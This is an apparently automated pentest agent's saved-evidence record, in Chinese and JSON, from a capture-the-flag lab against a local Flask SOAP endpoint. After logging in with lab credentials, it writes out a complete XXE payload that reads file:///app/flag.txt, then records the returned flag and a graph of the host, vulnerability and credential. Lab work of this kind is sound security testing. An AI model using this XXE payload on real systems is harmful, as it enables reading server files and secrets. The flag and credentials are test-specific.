# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体：http://127.0.0.1:32941/soap_service（Flask/Werkzeug 3.0.6 应用，登录后 dashboard 的 fetch 调用该 XML 接口）。动作：以 john 会话 Cookie（session=eyJ1c2VybmFtZSI6ImpvaG4ifQ.aw5SxQ.WxULBp5LETZ3zltaOBLSsi4uFfU，由 POST /login form username=john\u0026password=password123 获得）发送 Content-Type: application/xml 的 POST，body 为 \u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\u003c!DOCTYPE foo [\u003c!ENTITY xxe SYSTEM \"file:///app/flag.txt\"\u003e]\u003e\u003cGetAccountInfoRequest\u003e\u003caccount_id\u003e\u0026xxe;\u003c/account_id\u003e\u003c/GetAccountInfoRequest\u003e。观测：HTTP 200，响应 \u003cGetAccountInfoResponse\u003e\u003caccount_id\u003eflag{0abbab82-7e17-488e-8c06-c413564d6d4a}\u003c/account_id\u003e...，基线（account_id=123456）返回 \u003caccount_id\u003e123456\u003c/account_id\u003e\u003cbalance\u003e1000 USD\u003c/balance\u003e。含义：服务端 XML 解析开启外部实体（XXE），任意文件读取成立，已直接读出 /app/flag.txt 内容，任务目标达成。","identifier":"xxe_flag_evidence","state_delta":"{\"nodes\":[{\"id\":\"host:127.0.0.1:32941\",\"type\":\"host\",\"attributes\":{\"url\":\"http://127.0.0.1:32941/\",\"server\":\"Werkzeug/3.0.6 Python/3.8.20\"}},{\"id\":\"service:127.0.0.1:32941/soap_service\",\"type\":\"service\",\"attributes\":{\"protocol\":\"http\",\"path\":\"/soap_service\",\"content_type\":\"application/xml\"}},{\"id\":\"vuln:xxe-soap_service\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"XXE\",\"file_read\":\"/app/flag.txt\",\"flag\":\"flag{0abbab82-7e17-488e-8c06-c413564d6d4a}\"}},{\"id\":\"cred:john\",\"type\":\"credential\",\"attributes\":{\"username\":\"john\",\"password\":\"password123\"}}],\"edges\":[{\"from\":\"host:127.0.0.1:32941\",\"type\":\"runs_service\",\"to\":\"service:127.0.0.1:32941/soap_service\"},{\"from\":\"service:127.0.0.1:32941/soap_service\",\"type\":\"has_vulnerability\",\"to\":\"vuln:xxe-soap_service\"},{\"from\":\"cred:john\",\"type\":\"authenticates\",\"to\":\"host:127.0.0.1:32941\"}]}"}
```

